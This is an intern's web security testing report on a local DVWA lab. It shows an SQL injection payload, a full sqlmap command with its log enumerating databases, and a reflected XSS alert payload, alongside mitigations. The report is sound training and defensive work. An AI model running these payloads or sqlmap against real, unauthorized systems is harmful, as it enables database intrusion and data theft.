# Web Application Security Testing Report
**Internship:** Future Interns Cybersecurity  
**Track Code:** CS  
**Task:** 1  
**Date:** $(date +"%Y-%m-%d")  
**Tester:** [Your Name]

## Executive Summary
Security testing performed on vulnerable web applications to identify common vulnerabilities including SQL Injection and Cross-Site Scripting (XSS).

## 1. Environment Setup
- **Operating System:** Kali Linux
- **Container Runtime:** Podman 5.7.0
- **Testing Tools:** SQLMap 1.10
- **Target Applications:** DVWA (Damn Vulnerable Web App) and public test sites

## 2. SQL Injection Testing

### 2.1 Manual Testing (DVWA)
**Target:** http://localhost:8080/vulnerabilities/sqli/
**Payload:** `1' OR '1'='1`
**Result:** Application returned all user records, confirming SQL injection vulnerability.

### 2.2 Automated Testing (SQLMap)
**Tool:** SQLMap 1.10
**Command:** `sqlmap -u 'http://localhost:8080/vulnerabilities/sqli/?id=1&Submit=Submit' --cookie='PHPSESSID=[SESSION]; security=low' --batch`
**Results Summary:**
[19:22:10] [INFO] testing connection to the target URL
[19:22:11] [INFO] testing if the target URL content is stable
[19:22:11] [INFO] target URL content is stable
[19:22:11] [INFO] testing if GET parameter 'id' is dynamic
[19:22:11] [WARNING] GET parameter 'id' does not appear to be dynamic
[19:22:11] [INFO] heuristic (basic) test shows that GET parameter 'id' might be injectable (possible DBMS: 'MySQL')
[19:22:12] [INFO] heuristic (XSS) test shows that GET parameter 'id' might be vulnerable to cross-site scripting (XSS) attacks
[19:22:12] [INFO] testing for SQL injection on GET parameter 'id'
it looks like the back-end DBMS is 'MySQL'. Do you want to skip test payloads specific for other DBMSes? [Y/n] Y
for the remaining tests, do you want to include all tests for 'MySQL' extending provided level (1) and risk (1) values? [Y/n] Y
[19:22:12] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'
[19:22:12] [WARNING] reflective value(s) found and filtering out
[19:22:13] [INFO] testing 'Boolean-based blind - Parameter replace (original value)'
[19:22:13] [INFO] testing 'Generic inline queries'
[19:22:13] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause (MySQL comment)'
[19:22:15] [INFO] testing 'OR boolean-based blind - WHERE or HAVING clause (MySQL comment)'
[19:22:16] [INFO] testing 'OR boolean-based blind - WHERE or HAVING clause (NOT - MySQL comment)'
[19:22:17] [INFO] GET parameter 'id' appears to be 'OR boolean-based blind - WHERE or HAVING clause (NOT - MySQL comment)' injectable (with --not-string="Me")
[19:22:17] [INFO] testing 'MySQL >= 5.5 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (BIGINT UNSIGNED)'
[19:22:17] [INFO] testing 'MySQL >= 5.5 OR error-based - WHERE or HAVING clause (BIGINT UNSIGNED)'
[19:22:17] [INFO] testing 'MySQL >= 5.5 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXP)'
[19:22:17] [INFO] testing 'MySQL >= 5.5 OR error-based - WHERE or HAVING clause (EXP)'
[19:22:17] [INFO] testing 'MySQL >= 5.6 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (GTID_SUBSET)'
[19:22:17] [INFO] testing 'MySQL >= 5.6 OR error-based - WHERE or HAVING clause (GTID_SUBSET)'
[19:22:17] [INFO] testing 'MySQL >= 5.7.8 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (JSON_KEYS)'
[19:22:17] [INFO] testing 'MySQL >= 5.7.8 OR error-based - WHERE or HAVING clause (JSON_KEYS)'
[19:22:17] [INFO] testing 'MySQL >= 5.0 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)'
[19:22:17] [INFO] GET parameter 'id' is 'MySQL >= 5.0 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)' injectable 
[19:22:17] [INFO] testing 'MySQL inline queries'
[19:22:17] [INFO] testing 'MySQL >= 5.0.12 stacked queries (comment)'
[19:22:17] [INFO] testing 'MySQL >= 5.0.12 stacked queries'
[19:22:17] [INFO] testing 'MySQL >= 5.0.12 stacked queries (query SLEEP - comment)'
[19:22:17] [INFO] testing 'MySQL >= 5.0.12 stacked queries (query SLEEP)'
[19:22:17] [INFO] testing 'MySQL < 5.0.12 stacked queries (BENCHMARK - comment)'
[19:22:17] [INFO] testing 'MySQL < 5.0.12 stacked queries (BENCHMARK)'
[19:22:17] [INFO] testing 'MySQL >= 5.0.12 AND time-based blind (query SLEEP)'
[19:22:27] [INFO] GET parameter 'id' appears to be 'MySQL >= 5.0.12 AND time-based blind (query SLEEP)' injectable 
[19:22:27] [INFO] testing 'Generic UNION query (NULL) - 1 to 20 columns'
[19:22:27] [INFO] testing 'MySQL UNION query (NULL) - 1 to 20 columns'
[19:22:27] [INFO] automatically extending ranges for UNION query injection technique tests as there is at least one other (potential) technique found
[19:22:27] [INFO] 'ORDER BY' technique appears to be usable. This should reduce the time needed to find the right number of query columns. Automatically extending the range for current UNION query injection technique test
[19:22:28] [INFO] target URL appears to have 2 columns in query
[19:22:28] [INFO] GET parameter 'id' is 'MySQL UNION query (NULL) - 1 to 20 columns' injectable
[19:22:28] [WARNING] in OR boolean-based injection cases, please consider usage of switch '--drop-set-cookie' if you experience any problems during data retrieval
GET parameter 'id' is vulnerable. Do you want to keep testing the others (if any)? [y/N] N
sqlmap identified the following injection point(s) with a total of 154 HTTP(s) requests:
---
Parameter: id (GET)
    Type: boolean-based blind
    Title: OR boolean-based blind - WHERE or HAVING clause (NOT - MySQL comment)
--
---
[19:22:28] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Debian 9 (stretch)
web application technology: Apache 2.4.25
back-end DBMS: MySQL >= 5.0 (MariaDB fork)
[19:22:28] [INFO] fetching database names
available databases [2]:
[*] dvwa
[*] information_schema

[19:22:28] [INFO] fetched data logged to text files under '/root/.local/share/sqlmap/output/localhost'


**Vulnerability Confirmed:** SQL Injection
**Risk Level:** High
**Impact:** Unauthorized database access, data theft, data manipulation
**Mitigation:** Use parameterized queries, input validation, WAF

## 3. Cross-Site Scripting (XSS) Testing

### 3.1 Reflected XSS Test (DVWA)
**Target:** http://localhost:8080/vulnerabilities/xss_r/
**Payload:** <script>alert('XSS')</script>
**Result:** ALERT POPUP SUCCESSFUL - Reflected XSS vulnerability confirmed
**Evidence:** See screenshot xss_vulnerability.png
**Risk Level:** Medium
**Impact:** Session hijacking, credential theft, defacement
**Mitigation:** Input sanitization, Content Security Policy (CSP)

## 4. Tools and Methodology

### Tools Used:
1. SQLMap 1.10 - Automated SQL injection testing
2. Podman 5.7.0 - Container runtime for DVWA
3. DVWA - Damn Vulnerable Web Application (test target)
4. Browser Developer Tools - Manual testing and cookie extraction

### Methodology:
1. Environment setup with containerized test application
2. Manual vulnerability identification
3. Automated scanning with SQLMap
4. Documentation of findings and evidence collection

## 5. Recommendations
1. Input Validation: Implement strict input validation on all user inputs
2. Parameterized Queries: Use prepared statements for database operations
3. Web Application Firewall: Deploy WAF to filter malicious requests
4. Security Headers: Implement Content Security Policy (CSP) headers
5. Regular Testing: Conduct periodic security assessments

## 6. Evidence
- Screenshots available in /screenshots directory
- SQLMap raw output in sql_results.txt
- Container logs available via podman logs dvwa
